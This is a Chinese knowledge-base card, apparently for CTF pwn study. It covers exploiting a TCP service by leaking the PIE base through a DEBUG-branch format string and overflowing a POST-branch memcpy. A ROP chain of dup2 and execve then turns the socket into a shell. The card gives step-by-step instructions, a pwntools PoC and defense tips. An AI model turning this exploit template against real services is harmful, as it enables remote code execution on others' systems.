---
id: binary-pwn-stack-tcp-service-fmtstr-pie-rop-dup2-shell
title: accept 循环网络服务的组合栈溢出：DEBUG 分支格式串泄露 PIE、POST 分支 memcpy 溢出后 ROP dup2(连接 fd,0/1)+execve 才能拿到交互 shell
type: scenario
domain: binary
path: binary/pwn/stack
technique: tcp-service-fmtstr-pie-leak-rop-dup2-socket-shell
tags:
- pwn
- stack-overflow
- format-string
- pie
- rop
- dup2
- socket
- linux
- remote
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1085
  verified_at: '2026-12-12T19:25:11+08:00'
  notes: 已对照原文与13张图核对；accept循环/sprintf格式串泄PIE/memcpy(dest[15],URI,0x400)溢出/dup2(4,0/1)+execve交互shell与文章SlowServer一致；示例偏移与槽位已标注按目标重算；卡片无平台/比赛名；原文未标注受影响版本，未设affected_versions
url: /docs/binary/pwn/stack/binary-pwn-stack-tcp-service-fmtstr-pie-rop-dup2-shell/
draft: false
kb_aliases:
- 服务端 pwn dup2 套接字
- dup2(4,0) dup2(4,1) execve
- accept 连接 fd 交互 shell
- DEBUG 格式串泄露 PIE
- POST memcpy 0x400 栈溢出
- 网络服务双分支组合利用
---

## 一句话结论

对自行 `socket/bind/listen/accept` 的 TCP 服务做 pwn 时，同一服务不同请求方法各有一个漏洞：DEBUG 分支把用户输入直接交给 `sprintf` 再写回套接字（格式串，可 `%N$p` 泄露 PIE 基址），POST 分支把用户可控串 `memcpy` 进 15 字节栈缓冲区（栈溢出）；由于进程的 stdin/stdout 并不指向客户端连接，ROP 必须先 `dup2(连接fd, 0)`、`dup2(连接fd, 1)` 把套接字复制到标准输入输出，再 `execve("/bin/sh")`，否则拿到的 shell 没有输入输出、无法交互。

## 原理

- **服务结构**：`main` 建监听套接字并循环 `accept`，对每个连接 `read` 后交给 `handle_request`；`handle_request` 用 `strtok(buf, "\t\r\n")` 取出 method 与 URI，按 `GET`/`DEBUG`/`POST` 分发到不同处理函数。所有输出都通过 `write(connfd, ...)` 直接写回该连接。
- **泄露分支（DEBUG）**：`handle_debug_request` 执行 `sprintf(s, a2); s[42]=0; write(connfd, s, strlen(s))`——用户可控串成为格式串，`%N$p` 可读出栈上保存的代码指针，减去 IDA 中该指令/返回地址的静态偏移即得 PIE 基址（二进制开启 PIE 时必需）。远程与本地栈布局可能不同，需要 `%i$p` 逐槽对比本地/远程输出、按“低 12 位与本地一致”的槽位确定索引。
- **溢出分支（POST）**：`handle_post_request` 把 URI 串 `memcpy(dest, a2, 0x400)` 拷进 15 字节的栈缓冲区，未校验长度，直接覆盖保存的 rbp 与返回地址；溢出数据放在请求行第二个 token（URI 位置）而不是请求体里，即 `POST <payload>`。
- **为什么 ROP 必须先 dup2**：目标进程是常驻服务，fd 0/1/2 是服务自身的标准流（通常指向 /dev/null 或日志），客户端数据走 `accept` 返回的新 fd（监听 fd=3 时连接 fd 通常为 4）。直接 `execve("/bin/sh")` 时 shell 的 stdin/stdout 仍是原来的 0/1，攻击者在 socket 上收不到任何输出、也发不进命令。
- **dup2 链**：`dup2(oldfd, newfd)` 原子复制 fd，把连接 fd 复制到 0 与 1（必要时也复制到 2）后，再 `execve("/bin/sh", 0, 0)`；shell 继承重定向后的 fd，socket 即成为交互终端。
- **fd 编号**：常见为 4（0/1/2 + 监听 fd=3）。若服务先打开了日志/配置文件，连接 fd 会更大；可先用 ROP 读 `/proc/self/fd` 枚举，或按 3-10 逐个尝试 dup2 后 execve。
- **取串技巧**：ROP 中 `execve` 的路径参数可指向栈上已写入的 `"/bin/sh\0"`（计算栈地址），也可用 gadget 把立即数写入可写段；不同题目的 gadget 集合不同，文章所用 `pop rdi; xor rdi, rbp` 等是避开坏字节的题目专用组合，通用做法是按 `pop rdi; ret` / `pop rsi; ret` / `pop rax; ret` / `syscall` 布置。

## 触发条件

- 目标为可访问的 TCP 服务（非 stdin/stdout 型），内部 `accept` 后在同一进程内解析并处理请求。
- 至少有一个回显/输出路径可触发格式串泄露（相当于任意读栈），且能获得 PIE 基址；或二进制无 PIE 可跳过泄露。
- 至少有一个栈溢出点，能覆盖返回地址且长度足够放 ROP 链。
- 远程栈布局与本地存在差异时，泄露槽位/偏移需通过 fuzz 对比确定。
- 有可用的 `syscall` gadget 与 `dup2`/`execve` 调用约定（x86-64：rax=33/59，rdi/rsi 传参）。

## 利用步骤

1. 逆向下发函数：确认 method 分发、DEBUG 的 `sprintf(用户串)` 与 POST 的 `memcpy(dest[15], 用户串, 0x400)`，记录两处偏移。
2. 用 `DEBUG %i$p \n` 逐槽扫描（同时开本地同版本进程对比输出），找到泄露代码指针的槽位，`pie_base = leak - 静态偏移`。
3. 按 `pop rdi/pop rsi/pop rax/syscall` 组装 ROP：`dup2(fd,0); dup2(fd,1); execve("/bin/sh",0,0)`，必要时先补一个 `ret` 做栈对齐。
4. 构造 `POST <填充+ROP>` 请求行（注意溢出数据在 URI 位置），发送后切交互。
5. 若 shell 无回显，检查 fd 编号（换 4→5/6…）、dup2 参数顺序或改用 ORW 直接读 flag。

## PoC

```python
from pwn import *
context(os='linux', arch='amd64')

# 1) DEBUG 分支格式串泄露 PIE（槽位按目标实际栈布局 fuzz 确定）
p = remote(host, 5555)
p.sendline(b"DEBUG %136$p \n")          # 示例槽位，远程/本地需对比低 12 位
base = int(p.recv(14), 16) - 0x2080     # 减去该泄露点的静态偏移
p.close()

# 2) POST 分支栈溢出 ROP：dup2(4,0); dup2(4,1); execve("/bin/sh")
pop_rax, pop_rdi, pop_rsi, syscall_g = base+OFF_POP_RAX, base+OFF_POP_RDI, base+OFF_POP_RSI, base+OFF_SYSCALL  # 按目标二进制搜索
chain  = p64(pop_rax) + p64(33) + p64(pop_rdi) + p64(4) + p64(pop_rsi) + p64(0) + p64(syscall_g)
chain += p64(pop_rax) + p64(33) + p64(pop_rdi) + p64(4) + p64(pop_rsi) + p64(1) + p64(syscall_g)
chain += p64(pop_rax) + p64(59) + p64(pop_rdi) + p64(binsh_addr) + p64(pop_rsi) + p64(0) + p64(syscall_g)

p = remote(host, 5555)
p.sendline(b"POST " + b"A"*off + chain)  # 溢出源是 URI token；off 按 dest[15]+saved rbp 计算
p.sendline(b"")
p.interactive()
```

说明：示例 gadget 偏移与泄露槽位均为某题具体值，实际按目标二进制重算；`binsh_addr` 可用栈上 `"/bin/sh\0"` 地址或写内存 gadget 构造。

## 变体与关联

- 格式化字符串泄露代码基址 + 二次溢出：[[binary-pwn-format-string-canary-pie-leak-ret2text-backdoor]]、[[binary-pwn-format-string-canary-libc-leak-rop-system]]。
- fd 重定向拿交互/恢复输出：[[binary-pwn-stack-close-stdout-blind-ret2libc-fd-restore]]（close(1) 后用 `exec 1>&0`）、[[linux-x64-dup2-execve-reverse-shell-shellcode]]（反弹 shell 的 dup2+execve shellcode）。
- 网络服务栈溢出的其它形态：[[ctf-pwn-tcp-server-fake-fd-gift-stack-pivot-orw]]（TCP 服务栈迁移 + 复用套接字 fd 走 ORW）、[[binary-pwn-stack-http-uri-unescape-overflow-stack-leak-shellcode]]（自制 HTTP 服务 URI 解码溢出）。
- 变体：无直接 execve 约束（seccomp）时改 ORW 把 flag 写到连接 fd；fd 未知时可在 ROP 中调用 `readlink("/proc/self/fd/…")` 或用 `fcntl(F_GETFD)` 探测。
- 边界：连接由独立进程/线程处理且 fd 传递不同、二进制 Full RELRO+PIE+Canary 且无泄露面、ROP 长度受限时链不成立。

## 检测与防御

- 检测：服务端异常长请求行/method token、短时间内 `%p`/`%N$p` 模式扫描；进程出现 `dup2`/`execve` 系统调用或派生 shell；连接进程的 fd 0/1 被替换为 socket。
- 防御：用 `snprintf` 而非 `sprintf` 处理用户串；拷贝前校验长度（`strlcpy`/显式上限）；开启 PIE/Canary/NX/Full RELRO 增加利用成本；服务进程最小权限、seccomp 限制 execve/dup2；对请求长度与内容做统一网关校验。
